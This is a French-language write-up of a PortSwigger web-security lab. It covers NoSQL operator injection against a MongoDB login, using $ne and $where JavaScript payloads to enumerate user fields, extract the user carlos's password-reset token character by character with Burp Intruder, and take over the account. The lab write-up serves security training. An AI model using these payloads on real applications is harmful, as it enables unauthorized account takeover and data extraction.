---
icon: database
---

# Extraction de champs inconnus avec des opérateurs NoSQL

### Exploiting NoSQL operator injection to extract unknown fields

{% embed url="https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-extract-unknown-fields" %}

La fonctionnalité de recherche d’utilisateur de ce laboratoire repose sur une base de données NoSQL MongoDB. Elle est vulnérable à une injection NoSQL.\
L’objectif est de se connecter en tant que **carlos**.

<figure><img src="../../.gitbook/assets/{277C3925-0B53-477E-B629-508C83C44FBC}.png" alt=""><figcaption></figcaption></figure>

#### Contexte initial

On dispose d’une fonctionnalité **Forgot password**.

La requête envoyée en POST vers `/forgot-password` ressemble à ceci :

```bash
csrf=55UFZpEwaPzlRg9d0CRKOf8OZ4GSm2jj&username=test
```

### Test d’injection NoSQL sur le login

Lors d’une tentative d’injection NoSQL sur le formulaire de connexion :

```json
{
  "username": "carlos",
  "password": { "$ne": "x" }
}
```

Le compte est bloqué et le message suivant apparaît :

> Account locked: please reset your password

<figure><img src="../../.gitbook/assets/{8AA0423A-572E-404D-B1FF-19C5A02F5754}.png" alt=""><figcaption></figcaption></figure>

#### Contournement du blocage avec `$where`

On observe que l’ajout du champ `$where` est interprété par le serveur :

* Si `$where` vaut `1` → le compte reste bloqué
* Si `$where` vaut `0` → le blocage disparaît

Exemple :

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "0"
}
```

Cela confirme que l’opérateur `$where` est exécutable.

<figure><img src="../../.gitbook/assets/{B8651D6B-3F36-4CE2-AD49-CB8CB44017AE}.png" alt=""><figcaption></figcaption></figure>

#### Limitation et changement de stratégie

L’idée initiale serait d’utiliser `$where` pour vérifier directement le mot de passe, par exemple :

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "this.password...."
}
```

Cependant, le compte étant verrouillé, cette approche n’est pas exploitable.\
Il faut donc passer par une **réinitialisation de mot de passe**.

#### Énumération des champs de l’objet utilisateur

On utilise `$where` pour énumérer les clés de l’objet utilisateur avec :

```javascript
Object.keys(this)[0].match('^.{X}Y.*')
```

Requête complète :

```json
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "Object.keys(this)[0].match('^.{X}Y.*')"
}
```

<figure><img src="../../.gitbook/assets/{626A5E1E-79DD-4597-B2F4-D52E1D7A1818}.png" alt=""><figcaption></figcaption></figure>

* `X` : position du caractère (0 à 20)

<figure><img src="../../.gitbook/assets/{B85296EB-95BD-4E53-936F-0741163612E0}.png" alt=""><figcaption></figcaption></figure>

* `Y` : caractères testés (`a-z`, `A-Z`, `0-9`)

<figure><img src="../../.gitbook/assets/{9219D408-EF68-4991-BDB1-05189A5307A2}.png" alt=""><figcaption></figcaption></figure>

Attaque envoyée via **Intruder** avec **Cluster Bomb**

#### Résultats de l’énumération des champs

En se basant sur la longueur de la réponse (**Content-Length**) :

* `Object.keys(this)[0]` → `id`

<figure><img src="../../.gitbook/assets/{202435A4-9CD7-4050-8883-7D51CD681489}.png" alt=""><figcaption></figcaption></figure>

```javascript
"$where": "Object.keys(this)[1].match('^.{X}Y.*')"
```

* `Object.keys(this)[1]` → `username`

<figure><img src="../../.gitbook/assets/image (84).png" alt=""><figcaption></figcaption></figure>

* `Object.keys(this)[2]` → `password`

```javascript
"$where": "Object.keys(this)[2].match('^.{X}Y.*')"
```

<figure><img src="../../.gitbook/assets/image (85).png" alt=""><figcaption></figcaption></figure>

* `Object.keys(this)[3]` → `email`
* `Object.keys(this)[4]` → `passwordReset`

> Le champ `passwordReset` n’apparaît que si une réinitialisation de mot de passe a été déclenchée pour **carlos**.

```javascript
"$where": "Object.keys(this)[4].match('^.{X}Y.*')"
```

#### Confirmation du champ `passwordReset`

<figure><img src="../../.gitbook/assets/image (86).png" alt=""><figcaption></figcaption></figure>

Accès à l’endpoint :

```bash
/forgot-password?passwordReset=
```

Réponse :

> Invalid token

Le champ existe bien

<figure><img src="../../.gitbook/assets/{278D99E9-61E8-4B8A-A82A-2676DB490B81}.png" alt=""><figcaption></figcaption></figure>

#### Énumération du token `passwordReset`

On passe ensuite à l’extraction de la valeur du token :

```javascript
"$where": "this.passwordReset.match('^.{X}Y.*')"
```

```javascript
{
  "username": "carlos",
  "password": {
    "$ne": "x"
  },
  "$where": "this.passwordReset.match('^.{X}Y.*')"
}
```

* `X` : position du caractère
* `Y` : caractères possibles

<figure><img src="../../.gitbook/assets/{A83C7CEC-440F-4296-9542-64CFD169FC13}.png" alt=""><figcaption></figcaption></figure>

* Envoi via **Intruder** (Cluster Bomb)

#### Résultat

Le token de réinitialisation de **carlos** est récupéré :

```bash
5d252f7e28f468ee
```

<figure><img src="../../.gitbook/assets/{A83C7CEC-440F-4296-9542-64CFD169FC13}.png" alt=""><figcaption></figcaption></figure>

#### Exploitation finale

Avec ce token, il est possible d’accéder à la fonctionnalité de réinitialisation du mot de passe et de définir un nouveau mot de passe pour **carlos**, permettant ainsi de se connecter à son compte et de valider le laboratoire.

<figure><img src="../../.gitbook/assets/{C19B93CE-1FAA-4E77-858C-B69A6E6450CC}.png" alt=""><figcaption></figcaption></figure>
